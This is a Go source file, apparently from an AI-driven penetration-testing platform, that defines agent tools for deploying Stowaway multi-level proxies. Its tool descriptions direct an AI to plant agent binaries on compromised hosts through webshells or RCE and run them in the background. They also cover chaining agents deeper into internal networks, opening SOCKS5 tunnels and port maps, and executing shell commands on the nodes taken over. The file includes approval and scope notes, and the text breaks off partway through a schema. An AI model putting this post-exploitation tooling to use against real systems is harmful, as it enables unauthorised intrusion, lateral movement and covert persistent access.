package server

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	actool "github.com/Autumn-27/norma/tool"
	"github.com/chu0119/pojun/agent"
	"github.com/chu0119/pojun/webshell"
)

// Stowaway 多级代理 Agent 工具集。
//
// AI 搭建代理时的第一优先级流程：
//   stowaway_deploy（启动/复用平台主机 Admin）
//   → stowaway_hint（按内网层数生成 Agent 命令）
//   → stowaway_stage_agent（经 Webshell 立足点写入内嵌 Agent 二进制）+ session_exec 启动
//   → stowaway_status（确认节点上线与层级）
//   → stowaway_node action=socks_start / forward_start / backward_start（交付代理地址）
//   → 多级内网：stowaway_node action=listen 在父节点监听并返回下一层 Agent 命令，
//     配合 stowaway_node action=upload/exec 把 Agent 投递到下一层主机
//   → stowaway_teardown 停止 Admin。
//
// 只有 Stowaway 无法实现（Admin 启动失败、无可用执行通道、目标平台/权限/端口受限等）时，
// 才回退使用 tunnel_deploy / suo5_deploy / reverse_proxy_deploy 等既有方案。

func (s *Server) stowawayHostTools() []actool.CoreTool {
	return []actool.CoreTool{
		s.toolStowawayDeploy(),
		s.toolStowawayStatus(),
		s.toolStowawayHint(),
		s.toolStowawayNode(),
		s.toolStowawayStageAgent(),
		s.toolStowawayTeardown(),
	}
}

func stowawayBoolParam(desc string) map[string]any {
	return map[string]any{"type": "boolean", "description": desc}
}

func stowawayRequireRunContext(ctx context.Context) error {
	ri := agent.RunInfoFrom(ctx)
	if ri.TaskID <= 0 && strings.TrimSpace(ri.SessionID) == "" {
		return errors.New("需要任务上下文（请在任务对话、task worker 或 AI 聊天会话中调用）")
	}
	return nil
}

func stowawayAgentAssetsSummary() []map[string]any {
	var out []map[string]any
	for _, a := range stowawayAssets() {
		if a.Role != "agent" {
			continue
		}
		out = append(out, map[string]any{
			"name": a.Name, "os": a.OS, "arch": a.Arch, "label": a.Label, "size": a.Size,
		})
	}
	return out
}

func stowawayDefaultAgentAsset(name string) string {
	name = strings.TrimSpace(name)
	if name == "" {
		return "linux_x64_agent"
	}
	return name
}

func stowawayStatusMap(st stowawayStatus) map[string]any {
	nodes := st.Nodes
	if nodes == nil {
		nodes = []stowawayNode{}
	}
	return map[string]any{
		"running":      st.Running,
		"pid":          st.PID,
		"started_at":   st.StartedAt,
		"config":       st.Config,
		"listen_addr":  st.ListenAddr,
		"addresses":    st.Addresses,
		"connect_host": st.ConnectHost,
		"nodes":        nodes,
		"ready":        st.Ready,
		"message":      st.Message,
		"error":        st.Error,
	}
}

func stowawayHintNotice(hint stowawayHint) string {
	bg := hint.BackgroundCommand
	if bg == "" {
		bg = hint.AgentCommand
	}
	if hint.Layer <= 1 {
		return fmt.Sprintf("第一层内网 Agent 命令已生成（平台资产 %s）。优先用 stowaway_stage_agent(session_id=..., asset=\"%s\", remote_path=..., chmod=true) 把内嵌 Agent 二进制经已登记 Webshell 立足点写到目标主机，再用 session_exec 直接执行 background_command（后台运行并重定向输入输出，避免阻塞 WebShell 请求导致超时断开）：%s；没有 Webshell 立足点时用内置文件下载服务器/Bash/现有 RCE 投递同一二进制并执行该后台命令。启动后调用 stowaway_status 确认节点上线并查看其内网层级。",
			hint.Asset, hint.Asset, bg)
	}
	return fmt.Sprintf("下一层内网（第 %d 层）Agent 命令已生成（平台资产 %s）。按 Admin 步骤在父节点开启监听（或直接 stowaway_node action=listen），把 Agent 二进制投递到下一层内网主机并用 session_exec/目标 shell 直接执行 background_command（后台运行并重定向输入输出，勿前台执行阻塞 WebShell）：%s。已有该主机 Webshell 可用 stowaway_stage_agent；否则可先用 stowaway_node action=upload(asset=\"%s\", remote_path=...) 上传到当前节点主机，再通过 stowaway_node action=exec 或目标主机 shell 投递执行该后台命令。连接成功后用 stowaway_status 查看节点图与层级。",
		hint.Layer, hint.Asset, bg, hint.Asset)
}

func stowawayErrWithOutput(err error, output string) error {
	if err == nil {
		return nil
	}
	msg := err.Error()
	if strings.TrimSpace(output) != "" {
		msg += "；控制台输出: " + strings.TrimSpace(output)
	}
	return errors.New(msg)
}

// ---------------------------------------------------------------------------
// stowaway_deploy
// ---------------------------------------------------------------------------

func (s *Server) toolStowawayDeploy() actool.CoreTool {
	return wrTool("stowaway_deploy",
		"【搭建代理优先使用】在平台主机部署/启动 Stowaway Admin（多级代理控制端；已运行则复用）。Stowaway 是平台最直观的多级代理方案：Admin 节点图自动计算 Agent 所处的内网层数并生成下一层 Agent 命令，可对每个节点做 SOCKS5/端口映射/文件传输。启动成功返回 running、listen_addr、connect_host、第一层内网 Agent 命令提示 hint（background_command 为可直接在 WebShell/session_exec 安全后台运行的命令，另含 agent_command + notes）及内嵌 Agent 平台资产列表；随后用 stowaway_stage_agent 把 Agent 写到目标主机并用 session_exec 直接执行 background_command（后台运行，勿前台运行常驻 Agent），stowaway_status 确认节点，stowaway_node action=socks_start/forward_start/backward_start 交付代理地址。若 Stowaway 启动失败或目标无法运行 Agent，再回退 tunnel_deploy / suo5_deploy / reverse_proxy_deploy。部署动作默认需要人工审批。",
		objSchema(map[string]any{
			"listen_host":    strParam("可选：Admin 监听地址，默认保留已保存配置（初始 0.0.0.0）"),
			"listen_port":    intParam("可选：Admin 监听端口（1-65535），默认保留已保存配置（初始 10000）"),
			"secret":         strParam("可选：节点通信密钥 -s（仅字母数字 . _ -；留空则沿用已保存配置，初始为空表示不加密）"),
			"protocol":       strParam("可选：下游协议 tcp（默认）| http | ws；http/ws 时 Agent 自动带 --up"),
			"tls_enable":     stowawayBoolParam("可选：启用 TLS（--tls-enable；双方都必须启用）"),
			"domain":         strParam("可选：TLS SNI / WebSocket Host（--domain）"),
			"heartbeat":      stowawayBoolParam("可选：启用心跳保活（--heartbeat）"),
			"advertise_host": strParam("可选：Agent 回连平台主机使用的 IP/域名，默认自动取本机网卡地址"),
			"admin_path":     strParam("可选：自定义 Stowaway Admin 程序路径，留空使用内置二进制"),
			"asset":          strParam("可选：生成第一层 Agent 命令使用的平台 Agent 资产名，默认 linux_x64_agent（可选值见 stowaway_status 的 agent_assets）"),
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if err := stowawayRequireRunContext(ctx); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			var a struct {
				ListenHost    string `json:"listen_host"`
				ListenPort    int    `json:"listen_port"`
				Secret        string `json:"secret"`
				Protocol      string `json:"protocol"`
				TLSEnable     *bool  `json:"tls_enable"`
				Domain        string `json:"domain"`
				Heartbeat     *bool  `json:"heartbeat"`
				AdvertiseHost string `json:"advertise_host"`
				AdminPath     string `json:"admin_path"`
				Asset         string `json:"asset"`
			}
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("参数解析失败: " + err.Error()), nil
			}
			mgr := s.stowaway()
			alreadyRunning := mgr.Running()
			if !alreadyRunning {
				cfg := mgr.configFromDB()
				patch := stowawayConfigPatch{}
				if v := strings.TrimSpace(a.ListenHost); v != "" {
					patch.ListenHost = &v
				}
				if a.ListenPort != 0 {
					v := a.ListenPort
					patch.ListenPort = &v
				}
				if v := strings.TrimSpace(a.Secret); v != "" {
					patch.Secret = &v
				}
				if v := strings.ToLower(strings.TrimSpace(a.Protocol)); v != "" {
					patch.Protocol = &v
				}
				if a.TLSEnable != nil {
					v := *a.TLSEnable
					patch.TLS = &v
				}
				if v := strings.TrimSpace(a.Domain); v != "" {
					patch.Domain = &v
				}
				if a.Heartbeat != nil {
					v := *a.Heartbeat
					patch.Heartbeat = &v
				}
				if v := strings.TrimSpace(a.AdvertiseHost); v != "" {
					patch.AdvertiseHost = &v
				}
				if v := strings.TrimSpace(a.AdminPath); v != "" {
					patch.AdminPath = &v
				}
				next := cfg.applyPatch(patch)
				if _, err := mgr.SaveConfig(next); err != nil {
					return actool.Errorf("保存 Stowaway 配置失败: " + err.Error()), nil
				}
			}
			if err := mgr.Start(); err != nil && !strings.Contains(err.Error(), "已在运行") {
				return actool.Errorf(fmt.Sprintf("启动 Stowaway Admin 失败: %v。请检查端口占用、内置 Admin 二进制与主机权限；若无法启动/目标无法运行 Stowaway Agent，可回退使用 tunnel_deploy（PHP/通用正向代理）、suo5_deploy（HTTP 正向代理）或 reverse_proxy_deploy（FRP 反向代理）。", err)), nil
			}
			st := mgr.Status(false)
			asset := stowawayDefaultAgentAsset(a.Asset)
			hint, herr := mgr.Hint(stowawayHintRequest{Asset: asset})
			out := map[string]any{
				"data":                 stowawayStatusMap(st),
				"reused_running_admin": alreadyRunning,
				"agent_assets":         stowawayAgentAssetsSummary(),
			}
			if herr != nil {
				out["hint_error"] = herr.Error()
			} else {
				out["hint"] = hint
				out["usage"] = stowawayHintNotice(hint)
			}
			out["notice"] = "Stowaway Admin 已就绪（平台主机全局托管）。用 hint.background_command 在目标主机后台运行 Agent（直接粘贴到 WebShell/session_exec；勿前台执行常驻 Agent 以免阻塞请求导致 WebShell 超时断开；先确认目标可访问命令中的 connect_host:listen_port；若填错 advertise_host 可先 stowaway_teardown 后带 advertise_host 重新部署），再用 stowaway_status 查看节点；需要从平台主机访问内网时用 stowaway_node action=socks_start 启动 SOCKS5，多级内网用 stowaway_node action=listen 扩展下一层。结束时用 stowaway_teardown 停止 Admin。"
			return jsonResult(out)
		})
}

// ---------------------------------------------------------------------------
// stowaway_status
// ---------------------------------------------------------------------------

func (s *Server) toolStowawayStatus() actool.CoreTool {
	return roTool("stowaway_status",
		"查看平台主机 Stowaway Admin 状态、在线节点树与内网层级（nodes 含 id/parent_id/layer/layer_label/ip/host/hostname/user/memo/children）、各平台内嵌 Agent 资产列表，以及第一层内网 Agent 命令提示。AI 搭建或管理 Stowaway 代理前后先调用本工具确认 Admin 是否运行、节点是否上线及其所处层数；未运行时用 stowaway_deploy 启动。",
		objSchema(map[string]any{
			"asset": strParam("可选：生成第一层 Agent 命令提示使用的平台资产名，默认 linux_x64_agent"),
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a struct {
				Asset string `json:"asset"`
			}
			_ = json.Unmarshal(in, &a)
			mgr := s.stowaway()
			st := mgr.Status(false)
			out := map[string]any{
				"data":         stowawayStatusMap(st),
				"agent_assets": stowawayAgentAssetsSummary(),
			}
			asset := stowawayDefaultAgentAsset(a.Asset)
			if hint, err := mgr.Hint(stowawayHintRequest{Asset: asset}); err == nil {
				out["layer1_hint"] = hint
			}
			if !st.Running {
				out["notice"] = "Stowaway Admin 未运行；如需搭建代理请先调用 stowaway_deploy。"
			} else if len(st.Nodes) == 0 {
				out["notice"] = "Admin 已启动，尚未有 Agent 上线。用 layer1_hint.background_command 在目标主机后台运行第一层 Agent（可用 stowaway_stage_agent 写二进制后 session_exec 执行该后台命令）。"
			} else {
				out["notice"] = "节点列表中的 layer/layer_label 表示 Agent 所处内网层数；对指定节点扩展下一层调用 stowaway_node(action=\"listen\", node_id=...) 或 stowaway_hint(node_id=...)；启动代理调用 stowaway_node(action=\"socks_start\"/\"forward_start\"/\"backward_start\", node_id=...)。"
			}
			return jsonResult(out)
		})
}

// ---------------------------------------------------------------------------
// stowaway_hint
// ---------------------------------------------------------------------------

func (s *Server) toolStowawayHint() actool.CoreTool {
	return roTool("stowaway_hint",
		"按 Agent 所处内网层数生成 Stowaway Agent 启动命令与 Admin 操作步骤：不传 node_id 时生成第一层内网 Agent 命令（连回 Admin）；传 node_id 时生成挂在该节点下、属于下一层内网（layer+1）的 Agent 命令及 use/listen/mode/port 等 Admin 步骤。可指定 node_host（父节点对下一层可达的 IP/域名）、listen_port（父节点监听端口；省略则给出占位符）、asset（内嵌 Agent 平台资产名，默认 linux_x64_agent）与 agent_path（Agent 在目标主机上的实际保存路径/文件名；省略时用 ./<资产名>，已提前下载/上传 Agent 时用于生成匹配路径的命令）。",
		objSchema(map[string]any{
			"asset":       strParam("可选：Agent 平台资产名，默认 linux_x64_agent"),
			"node_id":     intParam("可选：父节点 id；省略表示生成第一层内网（直连 Admin）的 Agent 命令"),
			"node_host":   strParam("可选：父节点可达地址（下一层主机能访问的 IP/域名），默认取节点 detail 中的 IP"),
			"listen_port": intParam("可选：父节点监听端口；省略时命令中以 <监听端口> 占位"),
			"agent_path":  strParam("可选：Agent 在目标主机上的实际保存路径/文件名（如 /tmp/stowaway_agent 或 C:\\Temp\\agent.exe），默认 ./<资产名>；用于复用已提前下载/上传的 Agent"),
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var a stowawayHintRequest
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("参数解析失败: " + err.Error()), nil
			}
			if a.NodeID != nil && *a.NodeID < 0 {
				return actool.Errorf("无效的 node_id"), nil
			}
			a.Asset = stowawayDefaultAgentAsset(a.Asset)
			hint, err := s.stowaway().Hint(a)
			if err != nil {
				return actool.Errorf("生成 Stowaway 命令提示失败: " + err.Error()), nil
			}
			return jsonResult(map[string]any{
				"hint":   hint,
				"usage":  stowawayHintNotice(hint),
				"notice": "background_command 中的平台资产可从 stowaway_stage_agent（经 Webshell 立足点写入）或内置文件服务器/现有 RCE 投递到目标；在 WebShell/RCE/命令执行中请执行 background_command（后台运行，避免前台常驻进程阻塞请求导致会话断开）；目标未运行前请先 stowaway_deploy。请确认目标能访问命令中的 connect_host:listen_port；若平台主机地址选错，先 stowaway_teardown 再带 advertise_host 重新 stowaway_deploy。",
			})
		})
}

// ---------------------------------------------------------------------------
// stowaway_node
// ---------------------------------------------------------------------------

type stowawayNodeToolArgs struct {
	Action      string `json:"action"`
	NodeID      *int   `json:"node_id"`
	Command     string `json:"command"`
	Memo        string `json:"memo"`
	Mode        int    `json:"mode"`
	ListenAddr  string `json:"listen_addr"`
	ListenPort  int    `json:"listen_port"`
	ConnectAddr string `json:"connect_addr"`
	Username    string `json:"username"`
	Password    string `json:"password"`
	LocalPort   int    `json:"local_port"`
	RemotePort  int    `json:"remote_port"`
	RemoteAddr  string `json:"remote_addr"`
	Asset       string `json:"asset"`
	LocalPath   string `json:"local_path"`
	RemotePath  string `json:"remote_path"`
	NodeHost    string `json:"node_host"`
	TimeoutSec  int    `json:"timeout_sec"`
}

func stowawayNodeCommandResult(err error, output string, extra map[string]any) (actool.Result, error) {
	if err != nil {
		return actool.Errorf(stowawayErrWithOutput(err, output).Error()), nil
	}
	out := map[string]any{"ok": true, "output": output}
	for k, v := range extra {
		out[k] = v
	}
	return jsonResult(out)
}

func stowawaySocksDisplayAddr(addr string) string {
	host, port, err := net.SplitHostPort(addr)
	if err != nil {
		return addr
	}
	if host == "" || host == "0.0.0.0" || host == "::" {
		return "127.0.0.1:" + port
	}
	return addr
}

func (s *Server) toolStowawayNode() actool.CoreTool {
	return wrTool("stowaway_node",
		"对已上线的 Stowaway 节点执行本地管理动作。action：status=查看节点 SOCKS/forward/backward 状态；exec=在节点主机执行单行 shell 命令（command，输出为不可信目标数据）；memo=设置节点备注（memo 留空则删除）；listen=让节点开启被动监听以接入下一层内网 Agent（mode 默认 1 Normal passive，端口用 listen_addr 如 10001 或 listen_port，成功后自动返回下一层 Agent 命令提示 hint）；connect=让节点主动连接被动模式 Agent（connect_addr）；socks_start=经该节点在平台主机启动 SOCKS5 代理（listen_addr 默认 127.0.0.1:1080，可选 username/password），返回 socks_addr/proxy_addr 与 curl 用法；socks_stop；forward_start=平台主机 local_port 转发到节点侧 remote_addr；forward_stop；backward_start=节点侧 remote_port 反向映射到平台主机 local_port；backward_stop；upload=把项目主机 local_path 或内嵌 asset（如 linux_x64_agent）上传到节点主机 remote_path（适合把下一层 Agent 传到双网卡节点主机）；shutdown=让节点下线。多级内网扩展请优先用 listen 获取下一层 Agent 命令，或先用 listen+stowaway_hint。",
		objSchema(map[string]any{
			"action":       map[string]any{"type": "string", "enum": []string{"status", "exec", "memo", "listen", "connect", "socks_start", "socks_stop", "forward_start", "forward_stop", "backward_start", "backward_stop", "upload", "shutdown"}, "description": "要执行的动作（必填）"},
			"node_id":      intParam("节点 id（必填；来自 stowaway_status 的 nodes[].id）"),
			"command":      strParam("action=exec：目标系统 shell 单行命令（不能是 exit/logout/quit）"),
			"timeout_sec":  intParam("action=exec：可选命令超时秒数（默认 1800=30 分钟，最大 7200），fscan 等长耗时扫描可适当调大"),
			"memo":         strParam("action=memo：备注内容；留空删除备注"),
			"mode":         intParam("action=listen：监听模式 1=Normal passive（默认）/ 2=IPTables Reuse / 3=SOReuse"),
			"listen_addr":  strParam("action=listen：[ip:]<port>，如 10001 或 0.0.0.0:10001；action=socks_start：平台主机监听地址，默认 127.0.0.1:1080"),
			"listen_port":  intParam("action=listen：监听端口（可替代 listen_addr，如 10001）"),
			"connect_addr": strParam("action=connect：被动模式 Agent 的监听地址 ip:port"),
			"username":     strParam("action=socks_start：可选 SOCKS5 用户名"),
			"password":     strParam("action=socks_start：可选 SOCKS5 密码（设置密码需同时设置用户名）"),
			"local_port":   intParam("action=forward_start：平台主机本地监听端口；action=backward_start：平台主机本地目标端口"),
			"remote_addr":  strParam("action=forward_start：节点侧要访问的远程目标 ip:port"),
			"remote_port":  intParam("action=backward_start：节点侧（agent 所在主机）监听端口"),
			"asset":        strParam("action=listen/upload：内嵌 Agent 平台资产名（如 linux_x64_agent / windows_x64_agent.exe）；upload 时与 local_path 二选一"),
			"local_path":   strParam("action=upload：项目主机本地文件路径（与 asset 二选一）"),
			"remote_path":  strParam("action=upload：上传到节点主机的目标路径（不能含空格）"),
			"node_host":    strParam("action=listen：可选，返回下一层 hint 时使用的父节点可达 IP/域名"),
		}, "action", "node_id"),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			if err := stowawayRequireRunContext(ctx); err != nil {
				return actool.Errorf(err.Error()), nil
			}
			var a stowawayNodeToolArgs
			if err := json.Unmarshal(in, &a); err != nil {
				return actool.Errorf("参数解析失败: " + err.Error()), nil
			}
			action := strings.ToLower(strings.TrimSpace(a.Action))
			if action == "" {
				return actool.Errorf("action 必填"), nil
			}
			if a.NodeID == nil || *a.NodeID < 0 {
				return actool.Errorf("node_id 必填"), nil
			}
			id := *a.NodeID
			mgr := s.stowaway()
			notReadyHint := "（请先确认 stowaway_deploy 已启动 Admin 且 stowaway_status 中该节点在线；若 Stowaway 不可用请回退 tunnel_deploy/suo5_deploy/reverse_proxy_deploy。）"
			switch action {
			case "status":
				st, raw, err := mgr.NodeStatus(id)
				if err != nil {
					return actool.Errorf(stowawayErrWithOutput(err, raw).Error() + notReadyHint), nil
				}
				return jsonResult(map[string]any{
					"ok": true, "node_id": id, "node_status": st, "output": raw,
					"notice": untrustedTargetNotice,
				})

			case "exec":
				cmd := strings.TrimSpace(a.Command)
				if cmd == "" {
					return actool.Errorf("command 必填"), nil
				}
				if strings.ContainsAny(cmd, "\r\n\x00") {
					return actool.Errorf("command 仅支持单行文本"), nil
				}
				if lower := strings.ToLower(cmd); lower == "exit" || lower == "logout" || lower == "quit" {
					return actool.Errorf("请勿执行 exit/logout/quit：会关闭当前 Stowaway shell 会话"), nil
				}
				if a.TimeoutSec < 0 || a.TimeoutSec > stowawayExecMaxTimeoutSec {
					return actool.Errorf(fmt.Sprintf("timeout_sec 必须在 1-%d 之间（留空默认 30 分钟）", stowawayExecMaxTimeoutSec)), nil
				}
				var timeout time.Duration
				if a.TimeoutSec > 0 {
					timeout = time.Duration(a.TimeoutSec) * time.Second
				}
				out, err := mgr.NodeExecTimeout(id, cmd, timeout)
				return stowawayNodeCommandResult(err, out, map[string]any{
					"node_id": id,
					"notice":  untrustedTargetNotice + " 可用本动作 chmod/后台运行已上传的 Stowaway Agent。",
				})

			case "memo":
				memo := strings.TrimSpace(a.Memo)
				if len(memo) > 256 || strings.ContainsAny(memo, "\r\n\x00") {
					return actool.Errorf("memo 不能超过 256 字符且不能包含换行"), nil
				}
				out, err := mgr.NodeMemo(id, memo)
				return stowawayNodeCommandResult(err, out, map[string]any{"node_id": id})

			case "listen":
				mode := a.Mode
				if mode == 0 {
					mode = 1
				}
				if mode < 1 || mode > 3 {
					return actool.Errorf("mode 仅支持 1（Normal passive）/ 2（IPTables Reuse）/ 3（SOReuse）"), nil
				}
				addr := ""
				if mode == 1 {
					raw := strings.TrimSpace(a.ListenAddr)
					if raw == "" && a.ListenPort > 0 {
						raw = strconv.Itoa(a.ListenPort)
					}
					if raw == "" {
						return actool.Errorf("action=listen 需要 listen_port 或 listen_addr（如 10001）"), nil
					}
					norm, err := validateStowawayHostPort("监听地址", raw, true)
					if err != nil {
						return actool.Errorf(err.Error()), nil
					}
					addr = norm
				}
				out, err := mgr.NodeListen(id, mode, addr)
				if err != nil {
					return actool.Errorf(stowawayErrWithOutput(err, out).Error() + notReadyHint), nil
				}
				portForHint := a.ListenPort
				if portForHint <= 0 && addr != "" {
					if n, perr := strconv.Atoi(addr); perr == nil {
						portForHint = n
					} else if _, p, perr := net.SplitHostPort(addr); perr == nil {
						portForHint, _ = strconv.Atoi(p)
					}
				}
				asset := stowawayDefaultAgentAsset(a.Asset)
				result := map[string]any{
					"ok": true, "node_id": id, "output": out, "mode": mode,
					"listen_addr": addr,
				}
				if hint, herr := mgr.Hint(stowawayHintRequest{
					Asset: asset, NodeID: &id, NodeHost: strings.TrimSpace(a.NodeHost), ListenPort: portForHint,
				}); herr == nil {
					result["hint"] = hint
					result["usage"] = stowawayHintNotice(hint)
				} else {
					result["hint_error"] = herr.Error()
				}
				result["notice"] = fmt.Sprintf("节点 #%d 已开启%s；在下一层内网主机执行 hint.background_command（后台运行）即可作为其子节点加入。投递二进制：已有下一层 Webshell 用 stowaway_stage_agent；否则可用 stowaway_node action=upload(asset=\"%s\", remote_path=...) 上传到当前节点主机再用 exec/目标 shell 转发执行。", id, addr, asset)
				return jsonResult(result)

			case "connect":
				addr, err := validateStowawayHostPort("connect_addr", strings.TrimSpace(a.ConnectAddr), false)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				out, err := mgr.NodeConnect(id, addr)
				return stowawayNodeCommandResult(err, out, map[string]any{
					"node_id": id, "connect_addr": addr,
					"notice": "已提交主动连接；随后调用 stowaway_status 刷新节点图确认新节点及其内网层数。",
				})

			case "socks_start":
				raw := strings.TrimSpace(a.ListenAddr)
				if raw == "" {
					raw = "127.0.0.1:1080"
				}
				if n, err := strconv.Atoi(raw); err == nil {
					raw = "127.0.0.1:" + strconv.Itoa(n)
				} else if strings.HasPrefix(raw, ":") {
					raw = "127.0.0.1" + raw
				}
				addr, err := validateStowawaySocksAddr(raw)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				user, err := validateStowawayToken("username", a.Username, false)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				pass, err := validateStowawayToken("password", a.Password, false)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				if pass != "" && user == "" {
					return actool.Errorf("设置 password 前请先设置 username"), nil
				}
				out, err := mgr.NodeSocks(id, addr, user, pass)
				if err != nil {
					return actool.Errorf(stowawayErrWithOutput(err, out).Error() + notReadyHint), nil
				}
				display := stowawaySocksDisplayAddr(addr)
				socksURL := "socks5://" + display
				return jsonResult(map[string]any{
					"ok": true, "node_id": id, "output": out,
					"socks_addr": socksURL, "proxy_addr": display,
					"usage":  fmt.Sprintf("SOCKS5 正向代理已在平台主机监听 %s（经节点 #%d 转发到内网）：curl --socks5-hostname %s http://<内网IP>/；或 ALL_PROXY=%s；代理仅平台主机可用。", display, id, display, socksURL),
					"notice": "按任务 scope 访问内网目标；可调用 register_pivot(kind=\"socks5\", proxy_url=\"" + socksURL + "\", target_cidr=..., evidence=...) 把跳板登记到网络地图；结束后用 stowaway_node(action=\"socks_stop\", node_id=" + strconv.Itoa(id) + ") 关闭。",
				})

			case "socks_stop":
				out, err := mgr.NodeStopSocks(id)
				return stowawayNodeCommandResult(err, out, map[string]any{"node_id": id})

			case "forward_start":
				if a.LocalPort < 1 || a.LocalPort > 65535 {
					return actool.Errorf("local_port 必须在 1-65535 之间"), nil
				}
				remote, err := validateStowawayHostPort("remote_addr", strings.TrimSpace(a.RemoteAddr), false)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				out, err := mgr.NodeForward(id, a.LocalPort, remote)
				if err != nil {
					return actool.Errorf(stowawayErrWithOutput(err, out).Error() + notReadyHint), nil
				}
				return jsonResult(map[string]any{
					"ok": true, "node_id": id, "output": out,
					"usage":  fmt.Sprintf("正向端口映射已启动：平台主机 0.0.0.0:%d → 节点 #%d 侧 %s（如 curl 127.0.0.1:%d 或连接 127.0.0.1:%d）。结束后用 stowaway_node(action=\"forward_stop\", node_id=%d)。", a.LocalPort, id, remote, a.LocalPort, a.LocalPort, id),
					"notice": "该映射在平台主机开放 1 个监听端口，请确认在授权与 OPSEC 范围内。",
				})

			case "forward_stop":
				out, err := mgr.NodeStopForward(id)
				return stowawayNodeCommandResult(err, out, map[string]any{"node_id": id})

			case "backward_start":
				if a.RemotePort < 1 || a.RemotePort > 65535 {
					return actool.Errorf("remote_port 必须在 1-65535 之间"), nil
				}
				if a.LocalPort < 1 || a.LocalPort > 65535 {
					return actool.Errorf("local_port 必须在 1-65535 之间"), nil
				}
				out, err := mgr.NodeBackward(id, a.RemotePort, a.LocalPort)
				if err != nil {
					return actool.Errorf(stowawayErrWithOutput(err, out).Error() + notReadyHint), nil
				}
				return jsonResult(map[string]any{
					"ok": true, "node_id": id, "output": out,
					"usage":  fmt.Sprintf("反向端口映射已启动：节点 #%d 所在主机监听 0.0.0.0:%d → 平台主机 127.0.0.1:%d（下一层内网主机连接 节点IP:%d 即可访问平台主机本地服务）。结束后用 stowaway_node(action=\"backward_stop\", node_id=%d)。", id, a.RemotePort, a.LocalPort, a.RemotePort, id),
					"notice": "该映射会在目标节点主机上开放监听端口，请确认在授权范围内。",
				})

			case "backward_stop":
				out, err := mgr.NodeStopBackward(id)
				return stowawayNodeCommandResult(err, out, map[string]any{"node_id": id})

			case "upload":
				remote, err := validateStowawayRemotePath("remote_path", strings.TrimSpace(a.RemotePath))
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				assetName := strings.TrimSpace(a.Asset)
				localPath := strings.TrimSpace(a.LocalPath)
				if assetName == "" && localPath == "" {
					return actool.Errorf("action=upload 需要 asset（内嵌 Agent 资产名）或 local_path（项目主机本地路径）"), nil
				}
				var size int64
				var removeTmp string
				var remoteName string
				if assetName != "" {
					asset, data, err := stowawayAssetByName(assetName)
					if err != nil {
						return actool.Errorf(err.Error()), nil
					}
					if asset.Role != "agent" {
						return actool.Errorf(fmt.Sprintf("%s 不是 Agent 资产；upload 的 asset 请使用 Agent 平台资产（见 agent_assets）", assetName)), nil
					}
					dir, err := mgr.transferDir()
					if err != nil {
						return actool.Errorf(err.Error()), nil
					}
					tmp := filepath.Join(dir, "stow_"+stowawayRandomHex(6)+"_"+asset.Name)
					if err := os.WriteFile(tmp, data, 0o600); err != nil {
						return actool.Errorf("释放内嵌 Agent 失败: " + err.Error()), nil
					}
					removeTmp = tmp
					localPath = tmp
					size = int64(len(data))
					remoteName = asset.Name
				} else {
					info, err := os.Stat(localPath)
					if err != nil || info.IsDir() {
						return actool.Errorf("local_path 不存在或不是文件: " + localPath), nil
					}
					size = info.Size()
					remoteName = filepath.Base(localPath)
				}
				if removeTmp != "" {
					defer os.Remove(removeTmp)
				}
				safeLocal, err := stowawayCLISafePath(localPath)
				if err != nil {
					return actool.Errorf(err.Error()), nil
				}
				out, resolvedRemote, err := mgr.NodeUploadFile(id, safeLocal, remote, remoteName)
				if err != nil {
					return actool.Errorf(stowawayErrWithOutput(err, out).Error() + notReadyHint), nil
				}
				return jsonResult(map[string]any{
					"ok": true, "node_id": id, "output": out,
					"remote_path": resolvedRemote, "size": size,
					"notice": "文件已通过 Stowaway 上传到该节点主机；若是 Agent 二进制，请继续用 stowaway_node(action=\"exec\", command=\"chmod +x <path> && <background_command>\") 或目标 shell 执行，把它作为下一层 Agent 加入网络（background_command 来自 stowaway_hint / listen 返回的 hint，已包含 nohup/start 后台重定向）。",
				})

			case "shutdown":
				out, err := mgr.NodeShutdown(id)
				if err != nil {
					return actool.Errorf(stowawayErrWithOutput(err, out).Error() + notReadyHint), nil
				}
				return stowawayNodeCommandResult(nil, out, map[string]any{
					"node_id": id,
					"notice":  "节点已下线；可调用 stowaway_status 刷新节点图。",
				})

			default:
				return actool.Errorf(fmt.Sprintf("不支持的 action: %s（支持 status/exec/memo/listen/connect/socks_start/socks_stop/forward_start/forward_stop/backward_start/backward_stop/upload/shutdown）", a.Action)), nil
			}
		})
}

// ---------------------------------------------------------------------------
// stowaway_stage_agent
// ---------------------------------------------------------------------------

func stowawayPOSIXQuote(v string) string {
	return "'" + strings.ReplaceAll(v, "'", `'\''`) + "'"
}

func (s *Server) toolStowawayStageAgent() actool.CoreTool {
	return wrTool("stowaway_stage_agent",
		"把内嵌 Stowaway Agent 二进制通过已登记的 Webshell 立足点写入目标主机（自动分块上传，无需把二进制塞进工具参数/Base64），用于在目标主机部署第一层或下一层 Stowaway Agent。优先用于搭建 Stowaway 代理：先 stowaway_deploy/stowaway_hint 获取 background_command，再用本工具把对应平台资产（如 linux_x64_agent、linux_arm64_agent、windows_x64_agent.exe；见 stowaway_status 的 agent_assets）写到目标路径（可选 chmod=true 自动 chmod +x），随后用 session_exec 直接执行 background_command（已包含 nohup/start 后台重定向）。不要在前台直接执行常驻 Agent，否则会阻塞 WebShell 请求导致超时断开。要求会话支持文件写入（普通 php/jsp/aspx/phpcmd/phpenc 等；suo5 会话不支持）；任务会话强制校验归属与 scope。",
		objSchema(map[string]any{
			"session_id":  intParam("已登记的 Webshell 立足点会话 id（list_sessions 返回；当前目标主机对应会话）"),
			"asset":       strParam("可选：内嵌 Agent 平台资产名，默认 linux_x64_agent（如 linux_x64_agent / linux_arm64_agent / windows_x64_agent.exe / windows_x86_agent.exe / freebsd_x86_agent）"),
